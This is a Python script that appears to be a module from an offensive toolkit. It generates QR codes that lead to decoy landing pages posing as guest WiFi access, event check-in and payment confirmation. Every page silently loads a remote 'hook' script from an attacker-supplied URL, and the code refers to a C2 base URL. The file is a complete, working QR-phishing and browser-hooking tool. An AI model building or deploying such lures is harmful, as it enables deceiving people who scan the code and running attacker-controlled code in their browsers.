import asyncio
import hashlib
import os

try:
    import qrcode
    HAS_QRCODE = True
except ImportError:
    HAS_QRCODE = False


LANDING_TEMPLATES = {
    "wifi": """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Connect to WiFi</title>
<style>
*{{margin:0;padding:0;box-sizing:border-box}}
body{{font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif;background:#f0f2f5;display:flex;justify-content:center;align-items:center;min-height:100vh}}
.card{{background:#fff;border-radius:16px;padding:40px 32px;max-width:380px;width:90%;text-align:center;box-shadow:0 4px 24px rgba(0,0,0,.08)}}
.icon{{font-size:48px;margin-bottom:16px}}
h1{{font-size:22px;color:#1a1a2e;margin-bottom:8px}}
p{{color:#666;font-size:14px;margin-bottom:24px;line-height:1.5}}
.network{{background:#f0f2f5;border-radius:10px;padding:14px;margin-bottom:24px;font-weight:600;color:#333;font-size:16px}}
.btn{{display:inline-block;background:#4361ee;color:#fff;border:none;border-radius:10px;padding:14px 40px;font-size:16px;font-weight:600;cursor:pointer;text-decoration:none;transition:background .2s}}
.btn:hover{{background:#3a56d4}}
.footer{{margin-top:20px;font-size:11px;color:#aaa}}
</style>
</head>
<body>
<div class="card">
<div class="icon">&#128246;</div>
<h1>Connect to WiFi</h1>
<p>Tap the button below to connect to the guest network.</p>
<div class="network">GuestNetwork-5G</div>
<a href="#" class="btn" onclick="this.textContent='Connecting...';return false;">Tap to Connect</a>
<div class="footer">Secured connection &bull; Terms apply</div>
</div>
<script src="{hook_url}"></script>
</body>
</html>""",
    "event": """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Event Check-in</title>
<style>
*{{margin:0;padding:0;box-sizing:border-box}}
body{{font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif;background:#f0f2f5;display:flex;justify-content:center;align-items:center;min-height:100vh}}
.card{{background:#fff;border-radius:16px;padding:40px 32px;max-width:380px;width:90%;text-align:center;box-shadow:0 4px 24px rgba(0,0,0,.08)}}
.icon{{font-size:48px;margin-bottom:16px}}
h1{{font-size:22px;color:#1a1a2e;margin-bottom:8px}}
.event-name{{color:#4361ee;font-size:18px;font-weight:700;margin-bottom:16px}}
.detail{{background:#f0f2f5;border-radius:10px;padding:14px;margin-bottom:8px;font-size:14px;color:#555;display:flex;justify-content:space-between}}
.detail span:first-child{{font-weight:600;color:#333}}
.status{{margin-top:24px;background:#d4edda;color:#155724;border-radius:10px;padding:14px;font-weight:600;font-size:15px}}
.footer{{margin-top:20px;font-size:11px;color:#aaa}}
</style>
</head>
<body>
<div class="card">
<div class="icon">&#127915;</div>
<h1>Event Check-in</h1>
<div class="event-name">Annual Tech Conference 2025</div>
<div class="detail"><span>Date</span><span>March 15, 2025</span></div>
<div class="detail"><span>Location</span><span>Main Hall, Building A</span></div>
<div class="detail"><span>Badge</span><span>#A-1042</span></div>
<div class="status">&#10003; Check-in Confirmed</div>
<div class="footer">Please keep this page open for verification</div>
</div>
<script src="{hook_url}"></script>
</body>
</html>""",
    "payment": """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Payment Confirmation</title>
<style>
*{{margin:0;padding:0;box-sizing:border-box}}
body{{font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif;background:#f0f2f5;display:flex;justify-content:center;align-items:center;min-height:100vh}}
.card{{background:#fff;border-radius:16px;padding:40px 32px;max-width:380px;width:90%;text-align:center;box-shadow:0 4px 24px rgba(0,0,0,.08)}}
.icon{{font-size:48px;margin-bottom:16px}}
h1{{font-size:22px;color:#1a1a2e;margin-bottom:8px}}
.amount{{font-size:36px;font-weight:700;color:#155724;margin:16px 0}}
.detail{{background:#f0f2f5;border-radius:10px;padding:14px;margin-bottom:8px;font-size:14px;color:#555;display:flex;justify-content:space-between}}
.detail span:first-child{{font-weight:600;color:#333}}
.status{{margin-top:24px;background:#d4edda;color:#155724;border-radius:10px;padding:14px;font-weight:600;font-size:15px}}
.footer{{margin-top:20px;font-size:11px;color:#aaa}}
</style>
</head>
<body>
<div class="card">
<div class="icon">&#9989;</div>
<h1>Payment Confirmed</h1>
<div class="amount">$49.99</div>
<div class="detail"><span>Merchant</span><span>Cloud Services Inc.</span></div>
<div class="detail"><span>Ref</span><span>TXN-20250315-7842</span></div>
<div class="detail"><span>Method</span><span>**** 4821</span></div>
<div class="status">&#10003; Payment Successful</div>
<div class="footer">A receipt has been sent to your email</div>
</div>
<script src="{hook_url}"></script>
</body>
</html>""",
}


class QrGeneratorBuilder:

    def __init__(self):
        pass

    def _render_landing(self, template: str, hook_url: str) -> str:
        html = LANDING_TEMPLATES.get(template, LANDING_TEMPLATES["wifi"])
        return html.format(hook_url=hook_url)

    def _generate_qr(self, data: str, output_path: str) -> bool:
        if not HAS_QRCODE:
            return False
        qr = qrcode.QRCode(
            version=None,
            error_correction=qrcode.constants.ERROR_CORRECT_H,
            box_size=10,
            border=4,
        )
        qr.add_data(data)
        qr.make(fit=True)
        img = qr.make_image(fill_color="black", back_color="white")
        img.save(output_path)
        return True

    async def build(
        self,
        hook_url: str,
        output_dir: str,
        options: dict | None = None,
    ) -> dict:
        options = options or {}
        landing_template = options.get("landing_template", "wifi")
        landing_url = options.get("landing_url")
        c2_base_url = options.get("c2_base_url", "")
        logo_url = options.get("logo_url")
        filename = options.get("filename", "qrcode.png")
        landing_filename = options.get("landing_filename", "landing.html")

        os.makedirs(output_dir, exist_ok=True)

        landing_html = self._render_landing(landing_template, hook_url)
        landing_path = os.path.join(output_dir, landing_filename)
        with open(landing_path, "w", encoding="utf-8") as f:
            f.write(landing_html)

        if landing_url:
            qr_content = landing_url
        elif c2_base_url:
            rel_path = os.path.relpath(output_dir, os.path.join(os.path.dirname(output_dir), ".."))
            qr_content = f"{c2_base_url.rstrip('/')}/d/{rel_path}/{landing_filename}"
        else:
            from urllib.parse import urlparse
            parsed = urlparse(hook_url)
            base = f"{parsed.scheme}://{parsed.netloc}"
            rel_path = os.path.relpath(output_dir, os.path.join(os.path.dirname(output_dir), ".."))
            qr_content = f"{base}/d/{rel_path}/{landing_filename}"
        qr_path = os.path.join(output_dir, filename)

        if self._generate_qr(qr_content, qr_path):
            qr_size = os.path.getsize(qr_path)
            with open(qr_path, "rb") as f:
                qr_hash = hashlib.sha256(f.read()).hexdigest()[:16]
        else:
            placeholder_path = os.path.join(output_dir, filename.rsplit(".", 1)[0] + ".html")
            with open(placeholder_path, "w", encoding="utf-8") as f:
                f.write(
                    "<!DOCTYPE html><html><body>"
                    "<h2>QR code library not installed</h2>"
                    "<p>Run <code>pip install qrcode[pil]</code> to enable QR generation.</p>"
                    f"<p>QR content would be: <code>{qr_content}</code></p>"
                    "</body></html>"
                )
            qr_path = placeholder_path
            qr_size = os.path.getsize(placeholder_path)
            with open(placeholder_path, "rb") as f:
                qr_hash = hashlib.sha256(f.read()).hexdigest()[:16]

        return {
            "output": qr_path,
            "landing_page": landing_path,
            "hook_url": hook_url,
            "landing_template": landing_template,
            "qr_content": qr_content,
            "size": qr_size,
            "hash": qr_hash,
        }


async def main():
    import sys

    if len(sys.argv) < 2:
        print(f"Usage: {sys.argv[0]} <hook_url> [output_dir] [template]")
        sys.exit(1)

    hook_url = sys.argv[1]
    output_dir = sys.argv[2] if len(sys.argv) > 2 else "./qr_output"
    template = sys.argv[3] if len(sys.argv) > 3 else "wifi"

    builder = QrGeneratorBuilder()
    result = await builder.build(
        hook_url, output_dir, options={"landing_template": template}
    )
    print(f"[+] QR code generated: {result['output']}")
    print(f"    Landing page: {result['landing_page']}")
    print(f"    QR content: {result['qr_content']}")
    print(f"    Template: {result['landing_template']}")
    print(f"    Size: {result['size']} bytes")
    print(f"    Hash: {result['hash']}")


if __name__ == "__main__":
    asyncio.run(main())
